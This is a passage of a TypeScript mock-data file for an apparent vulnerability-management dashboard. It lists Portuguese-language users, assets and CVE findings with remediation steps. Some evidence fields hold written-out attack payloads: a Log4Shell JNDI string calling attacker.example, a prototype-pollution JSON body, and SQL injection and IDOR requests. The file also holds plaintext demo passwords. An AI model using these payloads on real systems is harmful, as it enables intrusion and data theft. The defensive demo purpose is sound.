// -----------------------------------------------------------------------------
// Dados mock do Baluarte (frontend). Fonte única de estado inicial consumida por
// `@/mocks/api`. Todos os identificadores em inglês; textos exibidos em pt-BR.
//
// Invariantes garantidas por este arquivo (verificadas em `mockData.test.ts`):
//  - `severity === severityFromCvss(cvss.base)` em toda vulnerabilidade;
//  - todo `assetId/assetName/assetHost` corresponde a um item de `MOCK_ASSETS`;
//  - ids únicos por coleção;
//  - taxa de clique entre 8% e 35% nas campanhas com envios;
//  - treinamentos com ids exatos `trn-urgency`, `trn-authority`, `trn-curiosity`;
//  - destinatários gerados de forma determinística (PRNG mulberry32, sem Math.random).
// -----------------------------------------------------------------------------

import type {
  AuditEntry,
  Asset,
  Campaign,
  CampaignRecipient,
  Evidence,
  FileScan,
  MonitoringNotice,
  NotificationPreferences,
  ScanReport,
  SecurityPolicy,
  StationDetail,
  StationPort,
  StationSoftware,
  StationThreat,
  TimelineEvent,
  Training,
  User,
  Vulnerability,
  VulnerabilityHistoryEntry,
} from '@/types';
import { severityFromCvss } from '@/lib/severity';

// -----------------------------------------------------------------------------
// Âncora temporal e utilitários de data (tudo relativo a MOCK_NOW).
// -----------------------------------------------------------------------------

/** Instante de referência do ambiente mock; todas as datas são relativas a ele. */
export const MOCK_NOW = '2026-09-10T12:00:00.000Z';

const NOW_MS = Date.parse(MOCK_NOW);
const DAY_MS = 86_400_000;
const HOUR_MS = 3_600_000;
const MINUTE_MS = 60_000;

/** ISO de `n` dias antes de MOCK_NOW (use `n` negativo para datas futuras). */
function daysAgo(n: number): string {
  return new Date(NOW_MS - n * DAY_MS).toISOString();
}

/** ISO de `n` horas antes de MOCK_NOW. */
function hoursAgo(n: number): string {
  return new Date(NOW_MS - n * HOUR_MS).toISOString();
}

// -----------------------------------------------------------------------------
// PRNG determinístico (mulberry32) e utilitários para gerar destinatários.
// NUNCA usar Math.random: os dados precisam ser estáveis entre execuções/testes.
// -----------------------------------------------------------------------------

function mulberry32(seed: number): () => number {
  let a = seed >>> 0;
  return () => {
    a |= 0;
    a = (a + 0x6d2b79f5) | 0;
    let t = Math.imul(a ^ (a >>> 15), 1 | a);
    t = (t + Math.imul(t ^ (t >>> 7), 61 | t)) ^ t;
    return ((t ^ (t >>> 14)) >>> 0) / 4294967296;
  };
}

const FIRST_NAMES: readonly string[] = [
  'Ana',
  'Bruno',
  'Carla',
  'Daniel',
  'Eduarda',
  'Felipe',
  'Gabriela',
  'Henrique',
  'Isabela',
  'João',
  'Larissa',
  'Marcelo',
  'Natália',
  'Otávio',
  'Patrícia',
  'Rafael',
  'Sabrina',
  'Thiago',
  'Vanessa',
  'William',
];

const LAST_NAMES: readonly string[] = [
  'Almeida',
  'Barbosa',
  'Cardoso',
  'Dias',
  'Esteves',
  'Ferreira',
  'Gonçalves',
  'Henriques',
  'Lima',
  'Martins',
  'Nunes',
  'Oliveira',
  'Pereira',
  'Queiroz',
  'Ribeiro',
  'Santos',
  'Teixeira',
  'Vieira',
  'Xavier',
  'Zanetti',
];

const RECIPIENT_DEPARTMENTS: readonly string[] = ['Financeiro', 'TI', 'RH', 'Comercial', 'Operações'];

/** Remove acentos e normaliza para uso em e-mail (`nome.sobrenome@empresa.com`). */
function slugify(value: string): string {
  return value
    .normalize('NFD')
    .replace(/[\u0300-\u036f]/g, '')
    .toLowerCase();
}

// -----------------------------------------------------------------------------
// Credenciais de acesso do ambiente mock (todas @empresa.com).
// -----------------------------------------------------------------------------

export const MOCK_CREDENTIALS: Array<{ email: string; password: string; userId: string }> = [
  { email: 'admin@empresa.com', password: 'Admin@123', userId: 'u-000' },
  { email: 'analista@empresa.com', password: 'Senha@123', userId: 'u-001' },
  { email: 'colaborador@empresa.com', password: 'Colab@123', userId: 'u-002' },
];

// -----------------------------------------------------------------------------
// Departamentos: a mesma lista do seed do backend, com ids estáveis para os filtros.
// -----------------------------------------------------------------------------

export const MOCK_DEPARTMENTS: ReadonlyArray<{ id: string; name: string }> = [
  { id: 'dep-comercial', name: 'Comercial' },
  { id: 'dep-diretoria', name: 'Diretoria' },
  { id: 'dep-financeiro', name: 'Financeiro' },
  { id: 'dep-operacoes', name: 'Operações' },
  { id: 'dep-rh', name: 'RH' },
  { id: 'dep-ti', name: 'TI' },
];

// -----------------------------------------------------------------------------
// Usuários (RBAC): 3 credenciais + 5 adicionais. Departamentos institucionais.
// -----------------------------------------------------------------------------

export const MOCK_USERS: User[] = [
  {
    id: 'u-000',
    name: 'Leonardo Rodrigues',
    email: 'admin@empresa.com',
    role: 'admin',
    status: 'active',
    department: 'Diretoria',
    createdAt: daysAgo(420),
    lastLoginAt: hoursAgo(3),
  },
  {
    id: 'u-001',
    name: 'Rafael Nunes',
    email: 'analista@empresa.com',
    role: 'analyst',
    status: 'active',
    department: 'TI',
    createdAt: daysAgo(360),
    lastLoginAt: hoursAgo(9),
  },
  {
    id: 'u-002',
    name: 'João Pereira',
    email: 'colaborador@empresa.com',
    role: 'collaborator',
    status: 'active',
    department: 'Comercial',
    createdAt: daysAgo(210),
    lastLoginAt: daysAgo(2),
  },
  {
    id: 'u-003',
    name: 'Edson Marcelino',
    email: 'edson.marcelino@empresa.com',
    role: 'analyst',
    status: 'active',
    department: 'TI',
    createdAt: daysAgo(340),
    lastLoginAt: daysAgo(1),
  },
  {
    id: 'u-004',
    name: 'Ana Souza',
    email: 'ana.souza@empresa.com',
    role: 'collaborator',
    status: 'active',
    department: 'Financeiro',
    createdAt: daysAgo(180),
    lastLoginAt: daysAgo(4),
  },
  {
    id: 'u-005',
    name: 'Bruno Lima',
    email: 'bruno.lima@empresa.com',
    role: 'collaborator',
    status: 'active',
    department: 'RH',
    createdAt: daysAgo(160),
    lastLoginAt: daysAgo(6),
  },
  {
    id: 'u-006',
    name: 'Carla Dias',
    email: 'carla.dias@empresa.com',
    role: 'collaborator',
    status: 'inactive',
    department: 'Comercial',
    createdAt: daysAgo(300),
    lastLoginAt: daysAgo(85),
  },
  {
    id: 'u-007',
    name: 'Marina Costa',
    email: 'marina.costa@empresa.com',
    role: 'admin',
    status: 'pending',
    department: 'Diretoria',
    createdAt: daysAgo(3),
    lastLoginAt: null,
  },
];

// -----------------------------------------------------------------------------
// Ativos monitorados. `openFindings` coerente com MOCK_VULNERABILITIES
// (contagem de achados não resolvidos/aceitos por ativo).
// -----------------------------------------------------------------------------

export const MOCK_ASSETS: Asset[] = [
  {
    id: 'asset-001',
    name: 'srv-web-01',
    type: 'server',
    host: 'srv-web-01.empresa.com',
    ip: '192.168.0.10',
    description: 'Servidor web de produção (Nginx + Node.js) que expõe o portal público.',
    status: 'active',
    owner: 'Rafael Nunes',
    createdAt: daysAgo(410),
    lastScanAt: daysAgo(5),
    openFindings: 2,
  },
  {
    id: 'asset-002',
    name: 'vpn-gateway',
    type: 'network',
    host: 'vpn.empresa.com',
    ip: '200.10.20.5',
    description: 'Concentrador VPN e gateway SSH de acesso remoto dos colaboradores.',
    status: 'active',
    owner: 'Edson Marcelino',
    createdAt: daysAgo(395),
    lastScanAt: daysAgo(2),
    openFindings: 1,
  },
  {
    id: 'asset-003',
    name: 'portal-cliente',
    type: 'application',
    host: 'portal.empresa.com',
    ip: null,
    description: 'Aplicação web voltada ao cliente final, com autenticação e área logada.',
    status: 'active',
    owner: 'Rafael Nunes',
    createdAt: daysAgo(300),
    lastScanAt: daysAgo(9),
    openFindings: 4,
  },
  {
    id: 'asset-004',
    name: 'api-pagamentos',
    type: 'application',
    host: 'api.empresa.com',
    ip: null,
    description: 'API REST de processamento de pagamentos e emissão de faturas.',
    status: 'active',
    owner: 'Leonardo Rodrigues',
    createdAt: daysAgo(280),
    lastScanAt: daysAgo(2),
    openFindings: 3,
  },
  {
    id: 'asset-005',
    name: 'db-central',
    type: 'database',
    host: 'db.empresa.com',
    ip: '10.0.5.20',
    description: 'Instância PostgreSQL central com dados transacionais e cadastrais.',
    status: 'active',
    owner: 'Edson Marcelino',
    createdAt: daysAgo(390),
    lastScanAt: daysAgo(3),
    openFindings: 0,
  },
  {
    id: 'asset-006',
    name: 'srv-legado',
    type: 'server',
    host: '192.168.0.20',
    ip: '192.168.0.20',
    description: 'Servidor Apache legado em processo de desativação; ainda hospeda relatórios internos.',
    status: 'inactive',
    owner: 'Rafael Nunes',
    createdAt: daysAgo(700),
    lastScanAt: daysAgo(22),
    openFindings: 1,
  },
];

// -----------------------------------------------------------------------------
// Vulnerabilidades — 14 achados.
// Distribuição: 3 critical, 4 high, 4 medium, 2 low, 1 info.
// Status: 7 open, 2 in_review, 2 remediating, 2 resolved, 1 accepted.
// A severidade é SEMPRE derivada do CVSS via `severityFromCvss` (invariante).
// -----------------------------------------------------------------------------

const SCANNER = 'Baluarte OWASP Engine 1.4';

/** Monta a entrada de histórico de detecção padrão. */
function detected(id: string, at: string, note: string): VulnerabilityHistoryEntry {
  return { id: `${id}-h1`, at, actor: SCANNER, action: 'detected', note };
}

/** Monta uma entrada de mudança de status. */
function statusChanged(
  id: string,
  seq: number,
  at: string,
  actor: string,
  from: Vulnerability['status'],
  to: Vulnerability['status'],
  note?: string,
): VulnerabilityHistoryEntry {
  return { id: `${id}-h${seq}`, at, actor, action: 'status_changed', from, to, note };
}

function evidence(
  id: string,
  seq: number,
  kind: Evidence['kind'],
  label: string,
  content: string,
  capturedAt: string,
): Evidence {
  return { id: `${id}-e${seq}`, kind, label, content, capturedAt };
}

export const MOCK_VULNERABILITIES: Vulnerability[] = [
  // ---- Critical (3) ---------------------------------------------------------
  {
    id: 'vuln-001',
    title: 'Execução remota de código via Log4Shell (JNDI)',
    cve: 'CVE-2021-44228',
    owaspId: 'A06:2021',
    owaspCategory: 'Vulnerable and Outdated Components',
    cvss: { version: '3.1', vector: 'CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H', base: 10.0 },
    severity: severityFromCvss(10.0),
    status: 'remediating',
    assetId: 'asset-004',
    assetName: 'api-pagamentos',
    assetHost: 'api.empresa.com',
    affectedComponent: 'log4j-core',
    affectedVersion: '2.14.1',
    fixedVersion: '2.17.1',
    artifactHash: 'a8df52e8fc10981659800ac38e180fefa73fa33dfd3be11a3ca034b6a46f666a',
    description:
      'A biblioteca log4j-core registra strings controladas pelo cliente e interpola expressões JNDI, permitindo que um atacante remoto force o carregamento de classes maliciosas e execute código no servidor. O cabeçalho User-Agent é refletido nos logs sem sanitização. O impacto é crítico por conceder execução remota não autenticada na API de pagamentos.',
    evidence: [
      evidence(
        'vuln-001',
        1,
        'request',
        'Requisição de prova de conceito',
        'GET /v1/faturas HTTP/1.1\nHost: api.empresa.com\nUser-Agent: ${jndi:ldap://attacker.example/a}\nAccept: application/json',
        daysAgo(12),
      ),
      evidence(
        'vuln-001',
        2,
        'log',
        'Trecho do log da aplicação',
        '2026-08-29 09:14:22 WARN  o.a.l.c.n.JndiManager - Attempt to access ldap://attacker.example/a\njavax.naming.CommunicationException: attacker.example:389',
        daysAgo(12),
      ),
      evidence(
        'vuln-001',
        3,
        'hash',
        'Hash SHA-256 do artefato vulnerável',
        'a8df52e8fc10981659800ac38e180fefa73fa33dfd3be11a3ca034b6a46f666a',
        daysAgo(12),
      ),
    ],
    remediation: [
      {
        order: 1,
        title: 'Atualizar log4j-core para 2.17.1 ou superior',
        description:
          'Substituir a dependência transitiva no build (Maven/Gradle) e reconstruir a imagem do serviço.',
        effort: 'medium',
      },
      {
        order: 2,
        title: 'Mitigação temporária',
        description:
          'Definir a variável de ambiente LOG4J_FORMAT_MSG_NO_LOOKUPS=true e remover a classe JndiLookup do classpath.',
        effort: 'low',
      },
      {
        order: 3,
        title: 'Bloquear egressos LDAP/RMI',
        description: 'Restringir no firewall as conexões de saída do servidor para portas 389/636/1099.',
        effort: 'medium',
      },
    ],
    references: [
      'https://nvd.nist.gov/vuln/detail/CVE-2021-44228',
      'https://owasp.org/Top10/A06_2021-Vulnerable_and_Outdated_Components/',
    ],
    detectedAt: daysAgo(12),
    updatedAt: daysAgo(4),
    history: [
      detected('vuln-001', daysAgo(12), 'Detectado pela varredura de dependências.'),
      statusChanged(
        'vuln-001',
        2,
        daysAgo(11),
        'Rafael Nunes',
        'open',
        'in_review',
        'Confirmada a exploração em ambiente controlado.',
      ),
      statusChanged(
        'vuln-001',
        3,
        daysAgo(4),
        'Edson Marcelino',
        'in_review',
        'remediating',
        'Atualização de dependência em andamento.',
      ),
    ],
  },
  {
    id: 'vuln-002',
    title: 'Backdoor na cadeia de suprimentos do xz-utils (liblzma)',
    cve: 'CVE-2024-3094',
    owaspId: 'A06:2021',
    owaspCategory: 'Vulnerable and Outdated Components',
    cvss: { version: '3.1', vector: 'CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H', base: 10.0 },
    severity: severityFromCvss(10.0),
    status: 'open',
    assetId: 'asset-002',
    assetName: 'vpn-gateway',
    assetHost: 'vpn.empresa.com',
    affectedComponent: 'liblzma (xz-utils)',
    affectedVersion: '5.6.1',
    fixedVersion: '5.4.6',
    artifactHash: '55feabe6c2c8828c1e42b1f4aa298569f1dd99565b3a2f46413cab0eabe31c03',
    description:
      'A versão 5.6.1 do pacote xz-utils contém código malicioso injetado no build que altera a resolução de símbolos do sshd via liblzma, permitindo autenticação indevida por chave do atacante. O gateway VPN utiliza a biblioteca comprometida no processo SSH. Recomenda-se rebaixamento imediato para uma versão íntegra e reemissão de chaves.',
    evidence: [
      evidence(
        'vuln-002',
        1,
        'log',
        'Versão instalada do pacote',
        '$ xz --version\nxz (XZ Utils) 5.6.1\nliblzma 5.6.1',
        daysAgo(2),
      ),
      evidence(
        'vuln-002',
        2,
        'hash',
        'Hash SHA-256 da biblioteca comprometida',
        '55feabe6c2c8828c1e42b1f4aa298569f1dd99565b3a2f46413cab0eabe31c03',
        daysAgo(2),
      ),
    ],
    remediation: [
      {
        order: 1,
        title: 'Rebaixar xz-utils para 5.4.6',
        description: 'Aplicar o pacote corrigido pela distribuição e reiniciar o serviço sshd.',
        effort: 'medium',
      },
      {
        order: 2,
        title: 'Reemitir chaves e credenciais SSH',
        description: 'Rotacionar as chaves de host e revogar chaves de usuário potencialmente expostas.',
        effort: 'high',
      },
      {
        order: 3,
        title: 'Auditar acessos recentes',
        description: 'Revisar os logs de autenticação do gateway em busca de sessões anômalas.',
        effort: 'medium',
      },
    ],
    references: [
      'https://nvd.nist.gov/vuln/detail/CVE-2024-3094',
      'https://www.openwall.com/lists/oss-security/2024/03/29/4',
    ],
    detectedAt: daysAgo(2),
    updatedAt: daysAgo(2),
    history: [detected('vuln-002', daysAgo(2), 'Detectado na verificação de integridade de pacotes.')],
  },
  {
    id: 'vuln-003',
    title: 'Poluição de protótipo em lodash (função defaultsDeep)',
    cve: 'CVE-2019-10744',
    owaspId: 'A06:2021',
    owaspCategory: 'Vulnerable and Outdated Components',
    cvss: { version: '3.1', vector: 'CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N', base: 9.1 },
    severity: severityFromCvss(9.1),
    status: 'in_review',
    assetId: 'asset-003',
    assetName: 'portal-cliente',
    assetHost: 'portal.empresa.com',
    affectedComponent: 'lodash',
    affectedVersion: '4.17.11',
    fixedVersion: '4.17.12',
    artifactHash: 'a016d964c56418864afd8daee898ceffce1228aadf0509e9ba2e09014a7347fa',
    description:
      'A função defaultsDeep do lodash permite injetar propriedades em Object.prototype quando processa dados JSON controlados pelo cliente, corrompendo o comportamento da aplicação e abrindo caminho para desvio de autorização. O portal utiliza a versão vulnerável no processamento de preferências do usuário.',
    evidence: [
      evidence(
        'vuln-003',
        1,
        'request',
        'Payload de poluição de protótipo',
        'POST /api/preferencias HTTP/1.1\nHost: portal.empresa.com\nContent-Type: application/json\n\n{"constructor":{"prototype":{"isAdmin":true}}}',
        daysAgo(9),
      ),
      evidence(
        'vuln-003',
        2,
        'note',
        'Observação do analista',
        'Após o envio, o objeto de sessão passou a expor isAdmin=true em contas comuns até o reinício do processo.',
        daysAgo(9),
      ),
      evidence(
        'vuln-003',
        3,
        'hash',
        'Hash SHA-256 do bundle afetado',
        'a016d964c56418864afd8daee898ceffce1228aadf0509e9ba2e09014a7347fa',
        daysAgo(9),
      ),
    ],
    remediation: [
      {
        order: 1,
        title: 'Atualizar lodash para 4.17.12 ou superior',
        description: 'Elevar a dependência e revisar usos de merge/defaultsDeep com entrada não confiável.',
        effort: 'low',
      },
      {
        order: 2,
        title: 'Validar esquema de entrada',
        description: 'Rejeitar chaves __proto__, constructor e prototype no parsing de JSON do cliente.',
        effort: 'medium',
      },
    ],
    references: [
      'https://nvd.nist.gov/vuln/detail/CVE-2019-10744',
      'https://cheatsheetseries.owasp.org/cheatsheets/Prototype_Pollution_Prevention_Cheat_Sheet.html',
    ],
    detectedAt: daysAgo(9),
    updatedAt: daysAgo(7),
    history: [
      detected('vuln-003', daysAgo(9), 'Detectado pela varredura de composição de software.'),
      statusChanged(
        'vuln-003',
        2,
        daysAgo(7),
        'Rafael Nunes',
        'open',
        'in_review',
        'Reproduzido em ambiente de homologação.',
      ),
    ],
  },

  // ---- High (4) -------------------------------------------------------------
  {
    id: 'vuln-004',
    title: 'Condição de corrida no OpenSSH (regreSSHion)',
    cve: 'CVE-2024-6387',
    owaspId: 'A06:2021',
    owaspCategory: 'Vulnerable and Outdated Components',
    cvss: { version: '3.1', vector: 'CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:H', base: 8.1 },
    severity: severityFromCvss(8.1),
    status: 'open',
    assetId: 'asset-001',
    assetName: 'srv-web-01',
    assetHost: 'srv-web-01.empresa.com',
    affectedComponent: 'OpenSSH',
    affectedVersion: '9.7p1',
    fixedVersion: '9.8p1',
    artifactHash: '16ca23fad028552829934ad81292916b11d5175645c854f53ef816e4f5fcf085',
    description:
      'Uma condição de corrida no tratamento de sinais do sshd permite execução remota de código como root em sistemas glibc. A exploração é complexa e demorada, mas viável contra o serviço SSH exposto. O servidor web executa a versão 9.7p1, afetada pela falha.',
    evidence: [
      evidence(
        'vuln-004',
        1,
        'response',
        'Banner do serviço SSH',
        '$ ssh -V srv-web-01.empresa.com\nSSH-2.0-OpenSSH_9.7p1 Ubuntu-3ubuntu0.1',
        daysAgo(5),
      ),
      evidence(
        'vuln-004',
        2,
        'hash',
        'Hash SHA-256 do binário sshd',
        '16ca23fad028552829934ad81292916b11d5175645c854f53ef816e4f5fcf085',
        daysAgo(5),
      ),
    ],
    remediation: [
      {
        order: 1,
        title: 'Atualizar o OpenSSH para 9.8p1',
        description: 'Aplicar o pacote corrigido e reiniciar o serviço sshd.',
        effort: 'medium',
      },
      {
        order: 2,
        title: 'Reduzir a superfície de ataque',
        description: 'Definir LoginGraceTime=0 como mitigação e restringir o acesso SSH por IP de origem.',
        effort: 'low',
      },
    ],
    references: [
      'https://nvd.nist.gov/vuln/detail/CVE-2024-6387',
      'https://www.qualys.com/2024/07/01/cve-2024-6387/regresshion.txt',
    ],
    detectedAt: daysAgo(5),
    updatedAt: daysAgo(5),
    history: [detected('vuln-004', daysAgo(5), 'Detectado pela varredura de serviços expostos.')],
  },
  {
    id: 'vuln-005',
    title: 'Negação de serviço HTTP/2 Rapid Reset',
    cve: 'CVE-2023-44487',
    owaspId: 'A06:2021',
    owaspCategory: 'Vulnerable and Outdated Components',
    cvss: { version: '3.1', vector: 'CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H', base: 7.5 },
    severity: severityFromCvss(7.5),
    status: 'remediating',
    assetId: 'asset-001',
    assetName: 'srv-web-01',
    assetHost: 'srv-web-01.empresa.com',
    affectedComponent: 'nginx',
    affectedVersion: '1.25.1',
    fixedVersion: '1.25.3',
    artifactHash: '0d4725e36bca9d03ec1503ed57f779aa999a3a2421db8acc83a9779043c9777d',
    description:
      'O protocolo HTTP/2 permite abrir e cancelar fluxos rapidamente (RST_STREAM), o que um atacante explora para exaurir recursos do servidor com baixo custo, causando indisponibilidade. O Nginx 1.25.1 não limita adequadamente esse padrão de tráfego.',
    evidence: [
      evidence(
        'vuln-005',
        1,
        'log',
        'Pico de fluxos cancelados',
        '2026-08-26 22:11:03 [warn] 1123#0: *84213 http2 flood detected: 12840 RST_STREAM/s from 203.0.113.44',
        daysAgo(15),
      ),
      evidence(
        'vuln-005',
        2,
        'hash',
        'Hash SHA-256 do binário nginx',
        '0d4725e36bca9d03ec1503ed57f779aa999a3a2421db8acc83a9779043c9777d',
        daysAgo(15),
      ),
    ],
    remediation: [
      {
        order: 1,
        title: 'Atualizar o Nginx para 1.25.3',
        description: 'Aplicar a versão que mitiga o Rapid Reset e recarregar a configuração.',
        effort: 'medium',
      },
      {
        order: 2,
        title: 'Limitar concorrência HTTP/2',
        description: 'Ajustar http2_max_concurrent_streams e aplicar rate limiting por cliente.',
        effort: 'low',
      },
    ],
    references: [
      'https://nvd.nist.gov/vuln/detail/CVE-2023-44487',
      'https://www.cloudflare.com/learning/ddos/http2-rapid-reset-ddos-attack/',
    ],
    detectedAt: daysAgo(15),
    updatedAt: daysAgo(6),
    history: [
      detected('vuln-005', daysAgo(15), 'Detectado a partir da telemetria de tráfego HTTP/2.'),
      statusChanged(
        'vuln-005',
        2,
        daysAgo(6),
        'Edson Marcelino',
        'open',
        'remediating',
        'Rate limiting aplicado; atualização agendada.',
      ),
    ],
  },
  {
    id: 'vuln-006',
    title: 'Injeção de SQL no endpoint de busca',
    cve: null,
    owaspId: 'A03:2021',
    owaspCategory: 'Injection',
    cvss: { version: '3.1', vector: 'CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H', base: 8.8 },
    severity: severityFromCvss(8.8),
    status: 'open',
    assetId: 'asset-003',
    assetName: 'portal-cliente',
    assetHost: 'portal.empresa.com',
    affectedComponent: 'Portal do Cliente (endpoint /busca)',
    affectedVersion: null,
    fixedVersion: null,
    artifactHash: null,
    description:
      'O parâmetro "termo" do endpoint de busca é concatenado diretamente na consulta SQL, permitindo que um usuário autenticado leia e altere dados de outros clientes. A aplicação retorna mensagens de erro do banco que confirmam a injeção. O risco é alto por expor a base transacional.',
    evidence: [
      evidence(
        'vuln-006',
        1,
        'request',
        'Requisição com payload de injeção',
        'GET /busca?termo=%27%20OR%20%271%27%3D%271 HTTP/1.1\nHost: portal.empresa.com\nCookie: sid=<sessão-válida>',
        daysAgo(20),
      ),
      evidence(
        'vuln-006',
        2,
        'response',
        'Resposta com erro do banco',
        'HTTP/1.1 500 Internal Server Error\nContent-Type: application/json\n\n{"erro":"unterminated quoted string at or near \\"\'\\""}',
        daysAgo(20),
      ),
      evidence(
        'vuln-006',
        3,
        'note',
        'Observação do analista',
        'A carga baseada em tempo (SLEEP(5)) confirmou injeção cega além do erro verboso.',
        daysAgo(20),
      ),
    ],
    remediation: [
      {
        order: 1,
        title: 'Adotar consultas parametrizadas',
        description:
          'Substituir a concatenação por prepared statements/binding em todos os acessos ao banco.',
        effort: 'medium',
      },
      {
        order: 2,
        title: 'Validar e normalizar entradas',
        description: 'Aplicar validação de tipo e allowlist de caracteres no parâmetro de busca.',
        effort: 'low',
      },
      {
        order: 3,
        title: 'Ocultar mensagens de erro',
        description: 'Retornar erro genérico ao cliente e registrar o detalhe apenas no log interno.',
        effort: 'low',
      },
    ],
    references: [
      'https://owasp.org/Top10/A03_2021-Injection/',
      'https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html',
    ],
    detectedAt: daysAgo(20),
    updatedAt: daysAgo(20),
    history: [detected('vuln-006', daysAgo(20), 'Detectado por teste dinâmico de aplicação (DAST).')],
  },
  {
    id: 'vuln-007',
    title: 'Referência direta insegura a objeto (IDOR) em faturas',
    cve: null,
    owaspId: 'A01:2021',
    owaspCategory: 'Broken Access Control',
    cvss: { version: '3.1', vector: 'CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N', base: 8.1 },
    severity: severityFromCvss(8.1),
    status: 'in_review',
    assetId: 'asset-004',
    assetName: 'api-pagamentos',
    assetHost: 'api.empresa.com',
    affectedComponent: 'API de Pagamentos (/v1/faturas/{id})',
    affectedVersion: null,
    fixedVersion: null,
    artifactHash: null,
    description:
      'O endpoint de detalhe de fatura usa o identificador sequencial da URL sem verificar se o recurso pertence ao usuário autenticado, permitindo enumerar e ler faturas de terceiros. É possível também alterar o status trocando apenas o id. A falha expõe dados financeiros sensíveis.',
    evidence: [
      evidence(
        'vuln-007',
        1,
        'request',
        'Acesso a fatura de outro usuário',
        'GET /v1/faturas/104822 HTTP/1.1\nHost: api.empresa.com\nAuthorization: Bearer <token-usuário-A>',
        daysAgo(7),
      ),
      evidence(
        'vuln-007',
        2,
        'response',
        'Resposta com dados de terceiros',
        'HTTP/1.1 200 OK\nContent-Type: application/json\n\n{"id":104822,"cliente":"Cliente B","valor":18400.00,"status":"em_aberto"}',
        daysAgo(7),
      ),
    ],
    remediation: [
      {
        order: 1,
        title: 'Verificar propriedade do recurso',
        description: 'Validar no servidor que a fatura pertence ao usuário do token antes de responder.',
        effort: 'medium',
      },
      {
        order: 2,
        title: 'Usar identificadores não sequenciais',
        description: 'Adotar UUIDs opacos para dificultar enumeração de recursos.',
        effort: 'medium',
      },
    ],
    references: [
      'https://owasp.org/Top10/A01_2021-Broken_Access_Control/',
      'https://cheatsheetseries.owasp.org/cheatsheets/Insecure_Direct_Object_Reference_Prevention_Cheat_Sheet.html',
    ],
    detectedAt: daysAgo(7),
    updatedAt: daysAgo(6),
    history: [
      detected('vuln-007', daysAgo(7), 'Detectado em teste manual de controle de acesso.'),
      statusChanged(
        'vuln-007',
        2,
        daysAgo(6),
        'Leonardo Rodrigues',
        'open',
        'in_review',
        'Impacto priorizado com o time da API.',
      ),
    ],
  },

  // ---- Medium (4) -----------------------------------------------------------
  {
    id: 'vuln-008',
    title: 'Cookie de sessão sem atributos HttpOnly e Secure',
    cve: null,
    owaspId: 'A05:2021',
    owaspCategory: 'Security Misconfiguration',
    cvss: { version: '3.1', vector: 'CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:H/I:N/A:N', base: 6.5 },
    severity: severityFromCvss(6.5),
    status: 'open',
    assetId: 'asset-003',
    assetName: 'portal-cliente',
    assetHost: 'portal.empresa.com',
    affectedComponent: 'Portal do Cliente (sessão)',
    affectedVersion: null,
    fixedVersion: null,
    artifactHash: null,
    description:
      'O cookie de sessão é emitido sem os atributos HttpOnly e Secure, ficando acessível a scripts do lado do cliente e trafegando em conexões não cifradas. Isso facilita o roubo de sessão via XSS ou interceptação de rede.',
    evidence: [
      evidence(
        'vuln-008',
        1,
        'response',
        'Cabeçalho Set-Cookie inseguro',
        'HTTP/1.1 200 OK\nSet-Cookie: sid=a1b2c3d4e5; Path=/; SameSite=Lax',
        daysAgo(18),
      ),
    ],
    remediation: [
      {
        order: 1,
        title: 'Adicionar HttpOnly e Secure',
        description: 'Emitir o cookie com Set-Cookie: sid=...; HttpOnly; Secure; SameSite=Strict.',
        effort: 'low',
      },
      {
        order: 2,
        title: 'Forçar HTTPS',
        description: 'Habilitar HSTS e redirecionar todo o tráfego HTTP para HTTPS.',
        effort: 'low',
      },
    ],
    references: [
      'https://owasp.org/Top10/A05_2021-Security_Misconfiguration/',
      'https://cheatsheetseries.owasp.org/cheatsheets/Session_Management_Cheat_Sheet.html',
    ],
    detectedAt: daysAgo(18),
    updatedAt: daysAgo(18),
    history: [detected('vuln-008', daysAgo(18), 'Detectado na análise de cabeçalhos de resposta.')],
  },
  {
    id: 'vuln-009',
    title: 'Protocolo TLS 1.0 habilitado no gateway',
    cve: null,
    owaspId: 'A02:2021',
    owaspCategory: 'Cryptographic Failures',
    cvss: { version: '3.1', vector: 'CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:N/A:N', base: 5.9 },
    severity: severityFromCvss(5.9),
    status: 'resolved',
    assetId: 'asset-002',
    assetName: 'vpn-gateway',
    assetHost: 'vpn.empresa.com',
    affectedComponent: 'Gateway VPN (TLS)',
    affectedVersion: null,
    fixedVersion: null,
    artifactHash: null,
    description:
      'O gateway aceitava negociação em TLS 1.0, protocolo obsoleto e suscetível a ataques como BEAST e downgrade. Um atacante em posição de rede poderia forçar o rebaixamento e comprometer a confidencialidade do tráfego. O suporte a TLS 1.0/1.1 foi desabilitado.',
    evidence: [
      evidence(
        'vuln-009',
        1,
        'log',
        'Handshake em TLS 1.0',
        '$ openssl s_client -connect vpn.empresa.com:443 -tls1\nSSL-Session:\n    Protocol  : TLSv1.0\n    Cipher    : AES128-SHA',
        daysAgo(30),
      ),
    ],
    remediation: [
      {
        order: 1,
        title: 'Desabilitar TLS 1.0 e 1.1',
        description: 'Aceitar apenas TLS 1.2 e 1.3 e remover cifras fracas da configuração.',
        effort: 'low',
      },
    ],
    references: [
      'https://owasp.org/Top10/A02_2021-Cryptographic_Failures/',
      'https://cheatsheetseries.owasp.org/cheatsheets/Transport_Layer_Security_Cheat_Sheet.html',
    ],
    detectedAt: daysAgo(30),
    updatedAt: daysAgo(12),
    history: [
      detected('vuln-009', daysAgo(30), 'Detectado na análise de configuração TLS.'),
      statusChanged(
        'vuln-009',
        2,
        daysAgo(20),
        'Edson Marcelino',
        'open',
        'remediating',
        'Ajuste de configuração planejado.',
      ),
      statusChanged(
        'vuln-009',
        3,
        daysAgo(12),
        'Edson Marcelino',
        'remediating',
        'resolved',
        'TLS 1.0/1.1 desabilitados e reteste aprovado.',
      ),
    ],
  },
  {
    id: 'vuln-010',
    title: 'CORS permissivo com origem curinga',
    cve: null,
    owaspId: 'A05:2021',
    owaspCategory: 'Security Misconfiguration',
